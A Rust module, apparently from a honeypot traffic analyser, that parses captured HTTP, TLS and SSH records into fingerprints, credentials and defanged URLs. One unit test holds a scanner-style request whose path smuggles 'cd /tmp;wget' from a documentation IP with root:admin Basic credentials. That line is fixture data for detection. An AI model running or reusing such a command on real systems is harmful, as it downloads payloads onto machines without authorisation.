//! What the parsers make of one record (spec 11 §4–5, D-070): the protocol spoken and the keys it
//! adds to a summary's dimensions. Everything returned is traffic data (D-039): counted, and shown
//! escaped; URLs are defanged before they are kept.

use driveby_parse::ident::{self, Protocol, Transport};
use driveby_parse::{extract, http, ssh, tls};
use driveby_record::event::{Conn, Dgram};
use serde::Serialize;

/// The dimensions a record adds to, as `(dimension, key)`.
pub type Keys = Vec<(&'static str, String)>;

/// What one record holds.
#[derive(Debug, Default)]
pub struct Analysis {
    /// The protocol key: `http`, `tls`, `tls/http`, `unknown`, `none`.
    pub protocol: String,
    /// Keys for the other dimensions.
    pub keys: Keys,
    /// The parsed fields the rules match (R-014).
    pub fields: Fields,
}

/// The parsed fields of one record, for the rules (spec 11 §6). Every string is traffic data.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Fields {
    /// `tcp` or `udp`.
    pub transport: &'static str,
    /// The destination port (the original one, behind the catch-all).
    pub port: u16,
    /// The protocol key.
    pub protocol: String,
    /// The HTTP method.
    pub method: Option<String>,
    /// The HTTP path, without the query.
    pub path: Option<String>,
    /// The HTTP query.
    pub query: Option<String>,
    /// The HTTP `Host`.
    pub host: Option<String>,
    /// The HTTP `User-Agent`.
    pub user_agent: Option<String>,
    /// The HTTP headers, names lower case.
    pub headers: Vec<(String, String)>,
    /// The TLS server name.
    pub sni: Option<String>,
    /// JA4.
    pub ja4: Option<String>,
    /// The SSH client's software.
    pub ssh_client: Option<String>,
    /// HASSH.
    pub hassh: Option<String>,
    /// A user name sent (HTTP Basic).
    pub username: Option<String>,
    /// A password sent (HTTP Basic).
    pub password: Option<String>,
}

/// The JA4 and server name of a `ClientHello`.
fn hello(bytes: &[u8], keys: &mut Keys, fields: &mut Fields) -> Option<String> {
    let hello = tls::parse(bytes).ok()?;
    let ja4 = hello.ja4();
    fields.ja4 = Some(ja4.clone());
    keys.push(("ja4", ja4));
    fields.sni.clone_from(&hello.sni);
    hello.sni
}

/// Keys from a payload whose protocol is `protocol`.
fn payload(protocol: Protocol, bytes: &[u8], keys: &mut Keys, fields: &mut Fields) {
    match protocol {
        Protocol::Http | Protocol::HttpConnect | Protocol::Ssdp | Protocol::Rtsp => {
            if let Ok(r) = http::parse(bytes) {
                keys.push(("http_method", r.method.clone()));
                keys.push(("http_path", r.path.clone()));
                keys.push(("http_headers", r.header_order.clone()));
                fields.method = Some(r.method.clone());
                fields.path = Some(r.path.clone());
                fields.query.clone_from(&r.query);
                fields.host.clone_from(&r.host);
                fields.user_agent.clone_from(&r.user_agent);
                fields.headers = r
                    .headers
                    .iter()
                    .map(|(n, v)| (n.to_ascii_lowercase(), v.clone()))
                    .collect();
                if let Some(host) = r.host {
                    keys.push(("http_host", host));
                }
                if let Some(agent) = r.user_agent {
                    keys.push(("user_agent", agent));
                }
                if let Some(c) = r.basic {
                    fields.username = Some(c.user.clone());
                    fields.password = Some(c.password.clone());
                    keys.push(("username", c.user.clone()));
                    keys.push(("password", c.password.clone()));
                    keys.push(("credential", format!("{}:{}", c.user, c.password)));
                }
            }
        }
        Protocol::Ssh => {
            if let Ok(c) = ssh::parse(bytes) {
                fields.ssh_client = Some(c.software.clone());
                keys.push(("ssh_client", c.software));
                if let Some(k) = c.kexinit {
                    let hassh = k.hassh();
                    fields.hassh = Some(hassh.clone());
                    keys.push(("hassh", hassh));
                }
            }
        }
        _ => {}
    }
    for url in extract::find(bytes).urls {
        keys.push(("url", extract::defang(&url)));
    }
}

/// A port's usual protocol differing from the one spoken: `tcp/22 http`.
fn unexpected(transport: Transport, port: u16, spoken: Protocol, keys: &mut Keys) {
    if !spoken.is_known() {
        return;
    }
    if let Some(usual) = ident::expected(transport, port)
        && usual != spoken
    {
        let t = match transport {
            Transport::Tcp => "tcp",
            Transport::Udp => "udp",
        };
        keys.push(("unexpected", format!("{t}/{port} {}", spoken.name())));
    }
}

/// A TCP connection.
pub fn conn(c: &Conn) -> Analysis {
    conn_to(c, c.orig_dport.unwrap_or(c.dport))
}

/// A TCP connection sent to `port` (behind a router's forward, the public port: D-078).
pub fn conn_to(c: &Conn, port: u16) -> Analysis {
    let mut keys = Keys::new();
    let mut fields = Fields {
        transport: "tcp",
        port,
        ..Fields::default()
    };
    let inner = ident::identify(Transport::Tcp, &c.rx.0);
    let protocol = if let Some(t) = &c.tls {
        // The listener ended TLS: the hello is kept apart and `rx` holds what came inside.
        let parsed_sni = hello(&t.hello.0, &mut keys, &mut fields);
        if let Some(sni) = &t.sni {
            fields.sni = Some(sni.clone());
        } else if let Some(sni) = parsed_sni {
            keys.push(("sni", sni));
        }
        unexpected(Transport::Tcp, port, Protocol::Tls, &mut keys);
        payload(inner, &c.rx.0, &mut keys, &mut fields);
        if inner.is_known() {
            format!("tls/{}", inner.name())
        } else {
            "tls".to_owned()
        }
    } else {
        if inner == Protocol::Tls
            && let Some(sni) = hello(&c.rx.0, &mut keys, &mut fields)
        {
            keys.push(("sni", sni));
        }
        unexpected(Transport::Tcp, port, inner, &mut keys);
        payload(inner, &c.rx.0, &mut keys, &mut fields);
        inner.name().to_owned()
    };
    fields.protocol.clone_from(&protocol);
    Analysis {
        protocol,
        keys,
        fields,
    }
}

/// A UDP datagram.
pub fn dgram(d: &Dgram) -> Analysis {
    dgram_to(d, d.dport)
}

/// A UDP datagram sent to `port` (behind a router's forward, the public port: D-078).
pub fn dgram_to(d: &Dgram, port: u16) -> Analysis {
    let mut keys = Keys::new();
    let mut fields = Fields {
        transport: "udp",
        port,
        ..Fields::default()
    };
    let spoken = ident::identify(Transport::Udp, &d.data.0);
    unexpected(Transport::Udp, port, spoken, &mut keys);
    payload(spoken, &d.data.0, &mut keys, &mut fields);
    spoken.name().clone_into(&mut fields.protocol);
    Analysis {
        protocol: spoken.name().to_owned(),
        keys,
        fields,
    }
}

/// The fields of a payload sent to `port` (no TLS termination), as a rule example describes one.
pub fn fields(udp: bool, port: u16, bytes: &[u8]) -> Fields {
    let mut keys = Keys::new();
    let transport = if udp { Transport::Udp } else { Transport::Tcp };
    let mut fields = Fields {
        transport: if udp { "udp" } else { "tcp" },
        port,
        ..Fields::default()
    };
    let spoken = ident::identify(transport, bytes);
    if spoken == Protocol::Tls {
        hello(bytes, &mut keys, &mut fields);
    }
    payload(spoken, bytes, &mut keys, &mut fields);
    spoken.name().clone_into(&mut fields.protocol);
    fields
}

/// A `ClientHello`, as `dump --decode` shows it.
#[derive(Debug, Serialize)]
pub struct Hello {
    /// JA4.
    pub ja4: String,
    /// JA4's raw form.
    pub ja4_raw: String,
    /// The server name.
    pub sni: Option<String>,
    /// ALPN protocols (hostile text).
    pub alpn: Vec<String>,
}

/// An SSH client, as `dump --decode` shows it.
#[derive(Debug, Serialize)]
pub struct SshClient {
    /// The identification and key exchange offer.
    #[serde(flatten)]
    pub client: ssh::Client,
    /// HASSH, if the offer followed.
    pub hassh: Option<String>,
}

/// Everything the parsers found in a record (`dump --decode`).
#[derive(Debug, Serialize)]
pub struct Decoded {
    /// The protocol key, as in summaries.
    pub protocol: String,
    /// The `ClientHello`, from the TLS details or the payload.
    pub tls: Option<Hello>,
    /// The HTTP request head.
    pub http: Option<http::Request>,
    /// The SSH client.
    pub ssh: Option<SshClient>,
    /// URLs (defanged), addresses, commands, and markers in the payload.
    pub found: extract::Found,
}

fn decode_hello(bytes: &[u8]) -> Option<Hello> {
    let h = tls::parse(bytes).ok()?;
    Some(Hello {
        ja4: h.ja4(),
        ja4_raw: h.ja4_raw(),
        sni: h.sni.clone(),
        alpn: h
            .alpn
            .iter()
            .map(|a| String::from_utf8_lossy(a).into_owned())
            .collect(),
    })
}

fn decode_payload(
    transport: Transport,
    bytes: &[u8],
    protocol: String,
    tls: Option<Hello>,
) -> Decoded {
    let spoken = ident::identify(transport, bytes);
    let http = matches!(
        spoken,
        Protocol::Http | Protocol::HttpConnect | Protocol::Ssdp | Protocol::Rtsp
    )
    .then(|| http::parse(bytes).ok())
    .flatten();
    let ssh = (spoken == Protocol::Ssh)
        .then(|| ssh::parse(bytes).ok())
        .flatten()
        .map(|client| SshClient {
            hassh: client.kexinit.as_ref().map(ssh::Kexinit::hassh),
            client,
        });
    let mut found = extract::find(bytes);
    found.urls = found.urls.iter().map(|u| extract::defang(u)).collect();
    Decoded {
        protocol,
        tls,
        http,
        ssh,
        found,
    }
}

/// Decodes a TCP connection.
pub fn decode_conn(c: &Conn) -> Decoded {
    let protocol = conn(c).protocol;
    let hello = match &c.tls {
        Some(t) => decode_hello(&t.hello.0),
        None => decode_hello(&c.rx.0),
    };
    decode_payload(Transport::Tcp, &c.rx.0, protocol, hello)
}

/// Decodes a UDP datagram.
pub fn decode_dgram(d: &Dgram) -> Decoded {
    let protocol = dgram(d).protocol;
    decode_payload(Transport::Udp, &d.data.0, protocol, None)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::summary::tests::conn as conn_event;
    use driveby_record::Event;

    fn keys_of(event: &Event) -> Analysis {
        match event {
            Event::Conn(c) => conn(c),
            Event::Dgram(d) => dgram(d),
            _ => Analysis::default(),
        }
    }

    fn has(a: &Analysis, dimension: &str, key: &str) -> bool {
        a.keys.iter().any(|(d, k)| *d == dimension && k == key)
    }

    #[test]
    fn http_on_the_ssh_port() {
        let payload = b"GET /shell?cd+/tmp;wget+http://203.0.113.9/x HTTP/1.1\r\nHost: a\r\n\
            User-Agent: Hello\r\nAuthorization: Basic cm9vdDphZG1pbg==\r\n\r\n";
        let a = keys_of(&conn_event(1, "192.0.2.1", 22, 0, payload));
        assert_eq!(a.protocol, "http");
        assert!(has(&a, "unexpected", "tcp/22 http"), "{:?}", a.keys);
        assert!(has(&a, "http_method", "GET"));
        assert!(has(&a, "http_path", "/shell"));
        assert!(has(&a, "user_agent", "Hello"));
        assert!(has(&a, "credential", "root:admin"));
        assert!(
            has(&a, "url", "hxxp[://]203[.]0[.]113[.]9/x"),
            "{:?}",
            a.keys
        );
    }

    #[test]
    fn ssh_and_hassh() {
        let bytes = driveby_parse_test_ssh();
        let a = keys_of(&conn_event(1, "192.0.2.1", 22, 0, &bytes));
        assert_eq!(a.protocol, "ssh");
        assert!(has(&a, "ssh_client", "Go"));
        assert!(a.keys.iter().any(|(d, _)| *d == "hassh"));
        assert!(!a.keys.iter().any(|(d, _)| *d == "unexpected"));
    }

    /// An identification line and a short KEXINIT.
    fn driveby_parse_test_ssh() -> Vec<u8> {
        let mut payload = vec![20u8];
        payload.extend_from_slice(&[0; 16]);
        for list in [
            "curve25519-sha256",
            "ssh-ed25519",
            "aes128-ctr",
            "aes128-ctr",
        ]
        .into_iter()
        .chain(["hmac-sha2-256", "hmac-sha2-256", "none", "none", "", ""])
        {
            payload.extend_from_slice(&u32::try_from(list.len()).unwrap().to_be_bytes());
            payload.extend_from_slice(list.as_bytes());
        }
        payload.extend_from_slice(&[0; 5]);
        let mut bytes = b"SSH-2.0-Go\r\n".to_vec();
        bytes.extend_from_slice(&u32::try_from(payload.len() + 5).unwrap().to_be_bytes());
        bytes.push(4);
        bytes.extend(payload);
        bytes.extend_from_slice(&[0; 4]);
        bytes
    }

    #[test]
    fn terminated_tls_and_nothing_sent() {
        // The test connection on port 443 carries a Tls record with an SNI and no hello bytes.
        let a = keys_of(&conn_event(
            1,
            "192.0.2.1",
            443,
            0,
            b"GET / HTTP/1.1\r\n\r\n",
        ));
        assert_eq!(a.protocol, "tls/http");
        let a = keys_of(&conn_event(1, "192.0.2.1", 443, 0, b""));
        assert_eq!(a.protocol, "tls");
        let a = keys_of(&conn_event(1, "192.0.2.1", 8080, 0, b""));
        assert_eq!(a.protocol, "none");
        assert_eq!(a.keys, Keys::new());
    }
}
